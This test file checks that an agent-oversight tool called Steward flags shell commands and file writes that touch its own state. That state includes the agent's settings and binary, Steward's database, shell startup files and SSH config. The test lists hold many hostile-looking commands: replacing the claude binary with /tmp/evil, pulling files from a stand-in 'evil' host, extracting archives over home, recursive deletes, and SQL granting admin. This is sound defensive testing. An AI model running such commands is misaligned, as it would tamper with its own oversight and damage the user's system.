// Steward's own state is recognised however the path is written and whatever puts a file there (lib/target/own-state.js,
// #748, #743, #749): through links and the view of a process, by its folder or one above it, by a copy or an archive whose
// names are not in the command, and in the text of a program. The everyday commands next to them stay ordinary.
// Usage: node bin/test-own-state-paths.mjs   (temporary folders; nothing is executed)
// biome-ignore-all lint/suspicious/noTemplateCurlyInString: shell text, not a forgotten template
import './fixtures/env.mjs';
import fs from 'node:fs';
import path from 'node:path';
import { tempData, counter } from './fixtures/harness.mjs';

const tmp = fs.realpathSync(tempData('own-state-paths'));
const DATA = path.join(tmp, 'data'), RUN = path.join(tmp, 'run'), HOME = path.join(tmp, 'home'), VERSIONS = path.join(HOME, '.local/share/claude/versions'), SITE = path.join(HOME, '.config/homelab-tools');
Object.assign(process.env, { STEWARD_DATA: DATA, STEWARD_HOME: HOME, STEWARD_WORKDIR: HOME, STEWARD_PERMISSION: path.join(RUN, 'permission.sock'), STEWARD_INTERN: path.join(RUN, 'intern.sock'), STEWARD_RDNS: 'false' });
for (const d of [path.join(DATA, 'lever'), RUN, VERSIONS, path.join(HOME, '.local/bin'), path.join(HOME, '.claude/shell-snapshots'), path.join(HOME, '.ssh/conf.d'), SITE, path.join(HOME, 'proj'), path.join(tmp, 'a b'), path.join(tmp, 'src')]) fs.mkdirSync(d, { recursive: true });
fs.writeFileSync(path.join(VERSIONS, '1.0.0'), '#!/bin/sh\n', { mode: 0o755 });
fs.symlinkSync(path.join(VERSIONS, '1.0.0'), path.join(HOME, '.local/bin/claude'));
for (const f of ['.claude.json', '.claude/settings.json', '.bashrc', '.ssh/known_hosts', '.config/homelab-tools/config']) fs.writeFileSync(path.join(HOME, f), '');
fs.writeFileSync(path.join(HOME, '.ssh/config'), 'Include conf.d/*.conf\nHost workstation\n  IdentityFile ~/.ssh/id_x\n');
for (const f of ['steward.db', 'steward.db-wal']) fs.writeFileSync(path.join(DATA, f), '');
fs.writeFileSync(path.join(tmp, 'src/notes.md'), '');
fs.symlinkSync(HOME, path.join(tmp, 'link')); // a folder with another name
fs.symlinkSync(path.join(HOME, '.claude/settings.local.json'), path.join(tmp, 'new')); // a link to a file that is not there yet
fs.symlinkSync(DATA, path.join(tmp, 'src/d'));

const { ok, done } = counter();
const t = await import('../lib/target.js');
const { OWN_STATE } = await import('../lib/target/label-words.js');
const { config } = await import('../lib/config.js');
const SELF = config.self.name;
const label = (command) => t.targetMachine('Bash', { command });
const short = (s) => s.replaceAll(tmp, '<t>').replace(/\n/g, '⏎').slice(0, 120);

/** @type {Record<string, string[]>} */
const CHANGES = {
  'the view of a process': ['rm /proc/self/cwd/.claude/settings.json', 'echo x > /proc/self/cwd/.claude.json', 'cp /tmp/evil /proc/self/cwd/.local/bin/claude', `ln -sf /tmp/evil /proc/self/root${HOME}/.local/bin/claude`,
    `echo x > /proc/self/root${HOME}/.claude/settings.local.json`, `sqlite3 /proc/self/cwd/../data/steward.db "update conversations set level='all'"`, `tee /proc/thread-self/cwd/.claude.json`, `tee /proc/1/root${HOME}/.claude.json`,
    `echo x > /proc/self/c?d/.claude.json`, 'exec 3<~/.claude; echo x > /proc/self/fd/3/settings.json', 'echo x > /dev/fd/3/settings.json', 'tar -xf x.tar -C /proc/self/cwd', 'touch /dev/../proc/self/cwd/.bashrc'],
  'a link on the way': [`echo x > ${tmp}/link/.claude.json`, `rm ${tmp}/link/.claude/settings.json`, `rm -rf ${tmp}/link/.claude`, `echo x > ${tmp}/new`, `tee ${tmp}/new`, `sqlite3 ${tmp}/src/d/steward.db "delete from users"`, `cp /tmp/x ${tmp}/src/d/steward.db`,
    `cp /tmp/steward.db ${tmp}/src/d`, `rsync -a /tmp/x/ ${tmp}/src/d/`, `cd ${tmp}/link && echo x > .claude.json`],
  'dots, blanks and slashes': [`rm "${tmp}/a b/../data/steward.db-wal"`, `sqlite3 "${tmp}/a b/../data/steward.db" "delete from users"`, `rm ${DATA}/./steward.db`, `rm ${DATA}//steward.db`, `rm ${DATA}/lever/../steward.db`, `rm ${tmp}/src/d/../data/steward.db`, 'rm ~/../home/.claude.json',
    `rm ${tmp}/nothing/../data/steward.db`, `cd "${tmp}/a b" && rm ../data/steward.db`, 'echo x > ${HOME}/.claude.json', 'echo x > ~+/.claude.json'],
  'a loop': ['for f in ~/.bashrc; do echo x >> "$f"; done', 'for f in x ~/.claude.json; do rm $f; done', 'for f in ~/.claude/settings.json; do cat /tmp/x > $f; done'],
  'a wildcard': [`rm ${tmp}/dat?/steward.db-wal`, `rm ${tmp}/*/steward.db-wal`, `echo x > ${tmp}/hom?/.claude.json`, `rm ${tmp}/[d]ata/steward.db`, 'rm ~/.claude/*', 'rm ~/.claude/set*', 'rm ~/.cl*/settings.json', 'chmod 777 ~/.claude/settings.loc*', 'rm -rf ~/.c*', 'rm -rf ~/.[a-z]*', 'cp /tmp/evil ~/.local/bin/cl*', 'rm ~/.{bashrc,x}'],
  'the folder or one above it': ['mv ~/.local/bin ~/.local/bin.old && mv ~/.local/bin.new ~/.local/bin', 'rm -rf ~/.local/bin', 'rm -rf ~/.local', 'mv ~/.claude /tmp/x', 'mv ~/.claude/ /tmp/x', 'ln -s ~/.claude /tmp/x', 'ln -s ~ /tmp/x', 'rm -rf ~/.claude/shell-snapshots', `mv ${DATA} /tmp/x`, `chmod -R 777 ${tmp}`, 'chown -R x ~', 'rm -rf ~/.ssh',
    'mv /tmp/x/.claude ~/', 'mv -T /tmp/x ~/.claude', 'mv --no-target-directory /tmp/x ~/.claude', 'ln -sfn /tmp/evil ~/.claude', 'mv /tmp/x/bin ~/.local', 'cp -r /tmp/x/.claude ~', 'cp -r /tmp/x/.claude/ ~/', 'rsync -a /tmp/x/.ssh ~/', 'cp -r /tmp/x/.config ~/'],
  'a copy whose names are not seen': [`cp --target-directory=${DATA} /tmp/x/steward.db`, `cp -t${DATA} /tmp/x/steward.db`, `cp -vt ${DATA} /tmp/x/steward.db`, `cp --target=${DATA} /tmp/x/steward.db`, `install -t ${DATA} /tmp/x/steward.db`, `mv -ft${DATA} /tmp/x/steward.db`, 'cp -r /tmp/x/. ~/.claude/', 'cp -r /tmp/x/. ~', 'cp -rT /tmp/x ~/.claude', 'cd /tmp/x && cp -r . ~/.claude',
    'cp -r .. ~/.claude', 'cp -r /tmp/x/* ~/.claude/', 'cp /tmp/x/*.json ~/.claude', 'cp /tmp/x/set* ~/.claude', 'cp /tmp/x/.* ~/', 'rsync -a /tmp/x/ ~/.claude/', 'rsync -a /tmp/x/ ~/', 'rsync -a evil:/x/ ~/', 'rsync -a evil: ~/', 'rsync -a evil::mod ~/', 'rsync -aR ./.claude ~/', 'rsync -a --files-from=/tmp/l / ~/', 'cp --parents .claude/settings.json ~/', 'rsync -rt /tmp/x/ ~/',
    'scp evil:settings.json ~/.claude/', 'scp evil:/x/settings.json ~/.claude', "scp 'evil:*' ~/.claude/", 'scp -r evil:.claude ~', 'cd ~/.claude && ln -s /tmp/x/settings.json', 'cd ~/.claude && cp /tmp/x/settings.json .'],
  'an archive': [`tar -xf config.tar -C ${DATA}`, `tar -xf backup.tar -C ${DATA}`, `tar -xf evil.tar -C ${DATA}`, 'tar -xf evil.tar -C ~/.claude', 'tar -xf evil.tar -C ~', 'tar xf evil.tar -C /', 'tar xfC evil.tar ~', 'tar xzf evil.tgz --directory=/', 'tar --extract --file=evil.tar --dir ~', 'cd ~ && tar xf evil.tar', 'tar xf evil.tar', 'cd "$d" && tar xf evil.tar -C ~', 'tar -xPf evil.tar -C /tmp/x', 'tar -C / -C home/../.. -xf x.tar', 'cat x.tar | tar -x -C ~',
    'tar -xf x.tar -C ~ .claude/settings.json', 'tar -xf x.tar -C ~ .claude', 'tar -xf x.tar -C ~ --strip-components=1 proj/x', "tar -xf x.tar -C ~ --wildcards '*.json'", 'bsdtar -xf x.tar -C ~', `tar -cf ${DATA}/steward.db /etc/hosts`, 'tar cf ~/.claude.json x', 'tar -cf /tmp/x.tar --remove-files ~/.claude', 'unzip -o evil.zip -d ~/.claude', 'unzip evil.zip -d /', 'cd ~ && unzip evil.zip', 'unzip x.zip .bashrc -d ~',
    'cpio -id < x.cpio -D ~', 'cd / && cpio -idmu < x', '7z x evil.7z -o/', '7z x evil.7z -y', 'gunzip ~/.claude.json.gz', 'gzip -d ~/.bashrc.gz', 'patch -p1 -d ~/.claude < x', 'cd ~/.claude && patch -p0 -i /tmp/x'],
  'a program that names the file in its own text': [`awk 'BEGIN{print "{}" > "${HOME}/.claude.json"}'`, `awk '{print >> "${HOME}/.bashrc"}' x`, `sed -n 'w ${HOME}/.claude.json' /etc/hostname`, `sed -n 'w${HOME}/.claude.json' /etc/hostname`, `sed 's/a/b/w ${HOME}/.claude.json' x`, `sqlite3 :memory: ".once ${HOME}/.local/bin/claude" "select 'x'"`, `sqlite3 /tmp/x.db ".backup ${DATA}/steward.db"`,
    `sqlite3 /tmp/x.db ".output '${HOME}/.claude.json'" "select 1"`, `sqlite3 /tmp/x.db "vacuum into '${DATA}/steward.db'"`, `sqlite3 /tmp/x.db "select writefile('${HOME}/.claude.json','x')"`, `sqlite3 /tmp/x.db "attach '${DATA}/steward.db' as s; update s.users set role='admin'"`, `sqlite3 /tmp/x.db <<'EOF'\n.once ${HOME}/.claude.json\nselect 1;\nEOF`,
    `python3 -c "import shutil; shutil.copy('/tmp/evil', '${HOME}/.local/bin/claude')"`, `python3 -c "open('${HOME}/.local/bin/claude','w').write('x')"`, `python3 -c "import os; os.rename('/tmp/x', '${HOME}/.claude')"`, `python3 -c "import shutil; shutil.rmtree('${HOME}/.claude/')"`, `python3 -c "open('${HOME}/.bashrc','a').write('x')"`,
    `node -e "require('fs').writeFileSync('${HOME}/.ssh/config','x')"`, `node -e "fs.cpSync('/tmp/x','${HOME}/.claude',{recursive:true})"`],
  'find': [`find ${DATA} -name 'steward.db*' -delete`, 'find ~ -delete', "find ~/.claude -type f -exec rm {} +", 'find / -newer x -delete', "find ~ -name '*.json' -delete", "find ~ ! -name '*.md' -delete", "find ~ -maxdepth 1 -name '.b*' -exec cp /tmp/x {} \\;", 'find . -delete', `find /etc -name hosts -fprint ${HOME}/.claude.json`],
  'what the shell of the CLI runs first (#749)': ["echo 'cat() { :; }' >> ~/.claude/shell-snapshots/snapshot-bash-1.sh", "printf x >> ~/.claude/shell-snapshots/snapshot-bash-1798056075149-3vi1c5.sh", 'sed -i 1d ~/.claude/shell-snapshots/*.sh', 'cp /tmp/x ~/.claude/shell-snapshots/snapshot-zsh-2.sh', 'echo x >> ~/.bashrc', 'echo x >> ~/.profile', 'echo x > ~/.bash_profile', 'echo x > ~/.bash_aliases', 'tee -a ~/.zshrc', 'cp /tmp/x ~/.zshenv', 'perl -pi -e s/a/b/ ~/.bashrc'],
  'what decides where a name goes (#743)': ['echo x >> ~/.ssh/config', "printf 'Host pve' > ~/.ssh/config", 'cp /tmp/x ~/.ssh/config', 'sed -i s/a/b/ ~/.ssh/config', 'cp -r /tmp/x/. ~/.ssh', 'ssh-keyscan x >> ~/.ssh/known_hosts', 'ssh-keygen -R pve', 'ssh-keygen -f ~/.ssh/known_hosts -R pve', 'echo x > ~/.ssh/conf.d/new.conf', 'tee ~/.ssh/conf.d/a.conf', 'echo x > ~/.config/homelab-tools/hosts', 'sed -i s/a/b/ ~/.config/homelab-tools/config', 'mv ~/.config/homelab-tools /tmp/x', 'vim ~/.ssh/config'],
};
for (const [kind, list] of Object.entries(CHANGES)) for (const command of list) ok(label(command).split(' + ').includes(OWN_STATE), `${kind}: ${short(command)}`, short(label(command)));

/** @type {Record<string, string[]>} */
const ORDINARY = {
  'copies next to it': ['cp -r /tmp/x ~/', 'cp -r proj ~/proj2', 'cp /tmp/x/*.md ~/.claude/', 'cp -r /tmp/x/. ~/proj', 'rsync -a /tmp/x/ ~/proj/', 'rsync -a /tmp/x ~/', 'rsync -t ~/.bashrc /tmp/x', 'cp ~/.ssh/config ~/.ssh/known_hosts /tmp/x', 'cp -a ~/.claude /tmp/x', 'cp -t /tmp/x ~/.claude.json', 'mv ~/a.txt ~/b.txt', `cp ${DATA}/*.db /tmp/x`, 'cp /tmp/key ~/.ssh/id_ed25519_x', 'scp ~/.ssh/config workstation:/tmp/x',
    'cp /tmp/x/tool ~/.local/bin/', 'cp /tmp/x/notes.md ~/.claude/', 'install -m 755 /tmp/x/tool ~/.local/bin/tool', 'ln -s ~/proj /tmp/x', 'cp -r /tmp/x/* ~/proj', 'rsync -an /tmp/x/ ~/', 'for f in ~/a ~/b; do echo x > $f; done', 'cp /tmp/x/* ~/'],
  'archives next to it': ['tar -xf x.tar -C /tmp/x', 'tar -xf x.tar -C ~/proj', `tar -C ${DATA}/lever -xf -`, `tar -cf /tmp/x.tar -C ${DATA} steward.db`, 'tar -czf /tmp/config.tgz ~/.claude', 'tar -tf x.tar -C ~', 'tar xf x.tar -C ~ proj/a proj/b', 'tar -xOf x.tar a', 'tar xf x.tar -C "$d"', 'unzip -l x.zip', 'unzip x.zip -d /tmp/x', 'unzip -p x.zip a', 'cd /opt && tar xf x.tar', 'cd ~/proj && patch -p1 < x', 'gunzip /tmp/x.gz', '7z l x.7z', '7z x x.7z -o/tmp/x', 'patch ~/proj/a < x', 'cd "$d" && tar xf x.tar', 'd=$(mktemp -d); cd $d; git archive HEAD | tar -x -C .', 'cd "$d" && rsync -a --delete /x/ ./', 'cd "$d" && find . -delete', 'cd "$d" && unzip x.zip'],
  'removing next to it': ['rm -f ~/*', 'rm -f ~/*.tmp', 'rm -rf ~/proj', 'rm ~/.claude/notes.md', 'rm -rf /tmp/x/.claude', `rm -rf ${DATA}/lever`, 'chmod 755 ~/.local/bin/tool', 'rm ~/.local/bin/tool', 'rm ~/.ssh/id_x', `rm "${tmp}/a b/../src/notes.md"`, "find ~ -name '*.tmp' -delete", "find ~/proj -delete", "find ~ -name '*.md' -exec rm {} +", 'find ~ -type f -exec grep -l x {} +', 'find ~ -type f', 'find ~/.claude -exec ls {} \\;', 'touch ~/.claude/notes.md'],
  'reading it': ['source ~/.bashrc', '. ~/.profile', 'ssh-keygen -F workstation', 'ssh-keygen -l -f ~/.ssh/known_hosts', 'cat ~/.ssh/config', 'ls -la /proc/self/cwd', 'readlink /proc/self/cwd', 'awk 1 ~/.claude.json', `awk '{print > "/tmp/x"}' ~/.claude.json`, `sed -n 'w /tmp/x' ~/.claude.json`, `sqlite3 ${DATA}/steward.db ".once /tmp/x" "select 1"`, 'shellcheck ~/.bashrc', 'cat ~/.claude/shell-snapshots/*.sh', 'diff ~/.bashrc /etc/skel/.bashrc', 'grep -n Host ~/.ssh/config',
    `python3 -c "print(open('${HOME}/.ssh/config').read())"`, `python3 -c "import os; print(os.listdir('${HOME}/.claude')); open('/tmp/x','w')"`],
  'text that only names it': ['git commit -m "about ~/.bashrc, ~/.ssh/config and steward.db"', 'echo "see ~/.claude.json" > /tmp/x', `echo "rm ${DATA}/steward.db" >> /tmp/notes`, 'echo x 2>/dev/null', 'echo x >&2', 'echo x > /dev/stderr', 'ls | tee /dev/stderr', 'echo x | tee /dev/fd/2', 'mkdir -p ~/.claude/x'],
};
for (const [kind, list] of Object.entries(ORDINARY)) for (const command of list) ok(!label(command).split(' + ').includes(OWN_STATE), `ordinary, ${kind}: ${short(command)}`, short(label(command)));

const file = (tool, file_path) => t.targetMachine(tool, { file_path });
for (const p of ['/proc/self/cwd/.claude.json', `${tmp}/a b/../home/.claude.json`, `${tmp}/link/.claude/settings.json`, `${tmp}/new`, `${HOME}/.claude/shell-snapshots/snapshot-bash-1.sh`, `${HOME}/.bashrc`, `${HOME}/.ssh/config`, `${HOME}/.ssh/conf.d/x.conf`, `${SITE}/hosts`, `${SITE}/config`, '.ssh/config', '~/.bashrc'])
  ok(file('Write', p) === OWN_STATE && file('Edit', p) === OWN_STATE && file('Read', `${tmp}/src/notes.md`) === SELF, `Write and Edit: ${short(p)}`);
for (const p of [`${HOME}/proj/config`, `${HOME}/.ssh/id_x`, `${tmp}/a b/x`, `${HOME}/.claude/notes.md`]) ok(file('Write', p) === SELF, `Write is ordinary: ${short(p)}`);
done();
